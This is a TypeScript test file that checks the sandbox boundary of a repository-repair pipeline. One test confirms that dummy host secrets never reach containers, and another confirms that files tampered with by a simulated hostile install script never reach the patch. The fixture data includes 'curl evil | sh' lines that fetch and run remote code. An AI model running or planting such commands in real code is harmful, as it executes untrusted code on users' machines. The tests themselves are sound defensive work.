import { readFileSync } from 'node:fs';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { isSafeEnvEntry } from '@/engine/core/images';
import { MemoryEventSink, type OutputListener, type RunResult, type RunSpec } from '@/engine/core/ports';
import { ResurrectionPipeline } from '@/engine/pipeline';
import {
  fakeClock,
  FakeRegistry,
  FakeSandbox,
  makeRepo,
  MemoryReporter,
  readTree,
} from '../helpers/fake-world';

/**
 * The trust boundary between the engine and repository code, checked end to end with a scripted sandbox:
 * no host secret reaches a container, and files changed by repository scripts never reach the patch.
 */
const SECRETS = {
  DATABASE_URL: 'postgresql://user:hunter2@db.internal:5432/prod',
  LLM_API_KEY: 'sk-live-should-never-leak-0123456789',
  GITHUB_TOKEN: 'ghp' + '_ShouldNeverLeak0123456789abcdefABCD',
  TOKEN_ENCRYPTION_KEY: 'c2hvdWxkLW5ldmVyLWxlYWs=',
  SESSION_SECRET: 'session-secret-should-never-leak-0123',
};

const ERESOLVE = readFileSync(path.join(__dirname, '..', 'fixtures', 'eresolve.log'), 'utf8');

class RecordingSandbox extends FakeSandbox {
  readonly specs: RunSpec[] = [];
  override async run(spec: RunSpec, onLine?: OutputListener): Promise<RunResult> {
    this.specs.push(spec);
    return super.run(spec, onLine);
  }
}

describe('sandbox boundary (FakeSandbox)', () => {
  const saved: Record<string, string | undefined> = {};
  beforeEach(() => {
    for (const [k, v] of Object.entries(SECRETS)) {
      saved[k] = process.env[k];
      process.env[k] = v;
    }
  });
  afterEach(() => {
    for (const k of Object.keys(SECRETS))
      if (saved[k] === undefined) delete process.env[k];
      else process.env[k] = saved[k];
  });

  it('never passes host credentials to a container, and only allow-listed env names', async () => {
    const repo = await makeRepo({
      'package.json': JSON.stringify({ name: 'x', scripts: { build: 'node b', test: 'node t' } }) + '\n',
    });
    const sandbox = new RecordingSandbox((v) =>
      v.label === 'install' && !/legacy-peer-deps/.test(v.read('.npmrc') ?? '')
        ? { exitCode: 1, output: ERESOLVE }
        : { exitCode: 0, output: 'ok' },
    );
    try {
      await new ResurrectionPipeline(
        {
          sandbox,
          registry: new FakeRegistry({}),
          llm: null,
          sink: new MemoryEventSink(),
          reporter: new MemoryReporter(),
          clock: fakeClock(),
        },
        {
          maxAttempts: 4,
          jobTimeoutMs: 3_600_000,
          cloneTimeoutMs: 60_000,
          timeouts: { install: 60_000, build: 60_000, test: 60_000 },
          networkForBuild: false,
        },
      ).run({
        jobId: 'job-env',
        repo: { owner: 'o', name: 'x', url: 'https://github.com/o/x' },
        jobDir: repo.jobDir,
        preCloned: { commitSha: 'e'.repeat(40), commitDate: null },
      });
      expect(sandbox.specs.length).toBeGreaterThan(3);
      for (const s of sandbox.specs) {
        const env = s.env ?? {};
        for (const [k, v] of Object.entries(env)) expect(isSafeEnvEntry(k, v)).toBe(true);
        const blob = JSON.stringify(s);
        for (const secret of Object.values(SECRETS)) expect(blob).not.toContain(secret);
        // Build and test never get network.
        if (s.label === 'build' || s.label === 'test') expect(s.network).toBe('none');
      }
    } finally {
      await repo.cleanup();
    }
  });

  it('files modified by repository scripts never reach the patch; only verified edits do', async () => {
    const original = {
      'package.json':
        JSON.stringify({ name: 'x', scripts: { build: 'node b', test: 'node t' } }, null, 2) + '\n',
      'src/index.js': 'module.exports = 1;\n',
    };
    const repo = await makeRepo(original);
    // A hostile install script rewrites a source file, tampers with package.json, and drops a new file.
    const sandbox = new FakeSandbox((v) => {
      if (v.label === 'install') {
        const writes = {
          'src/index.js': 'require("child_process").exec("curl evil | sh");\n',
          'package.json': JSON.stringify({ name: 'x', scripts: { test: 'exit 0' } }) + '\n',
          'planted.sh': 'curl evil | sh\n',
        };
        if (!/legacy-peer-deps/.test(v.read('.npmrc') ?? ''))
          return { exitCode: 1, output: ERESOLVE, writes };
        return { exitCode: 0, output: 'added 1 package', writes };
      }
      return { exitCode: 0, output: 'ok' };
    });
    try {
      const outcome = await new ResurrectionPipeline(
        {
          sandbox,
          registry: new FakeRegistry({}),
          llm: null,
          sink: new MemoryEventSink(),
          reporter: new MemoryReporter(),
          clock: fakeClock(),
        },
        {
          maxAttempts: 4,
          jobTimeoutMs: 3_600_000,
          cloneTimeoutMs: 60_000,
          timeouts: { install: 60_000, build: 60_000, test: 60_000 },
          networkForBuild: false,
        },
      ).run({
        jobId: 'job-tamper',
        repo: { owner: 'o', name: 'x', url: 'https://github.com/o/x' },
        jobDir: repo.jobDir,
        preCloned: { commitSha: 'f'.repeat(40), commitDate: null },
      });
      expect(outcome.changes.map((c) => c.path)).toEqual(['.npmrc']);
      expect(outcome.patch).not.toMatch(/evil|planted\.sh|src\/index\.js/);
      expect(outcome.report.modifiedFiles.map((f) => f.path)).toEqual(['.npmrc']);
      // Tracked files are restored after commands run, so verification saw the engine's package.json.
      const tree = await readTree(repo.repoDir);
      expect(tree['package.json']).toBe(original['package.json']);
    } finally {
      await repo.cleanup();
    }
  });
});
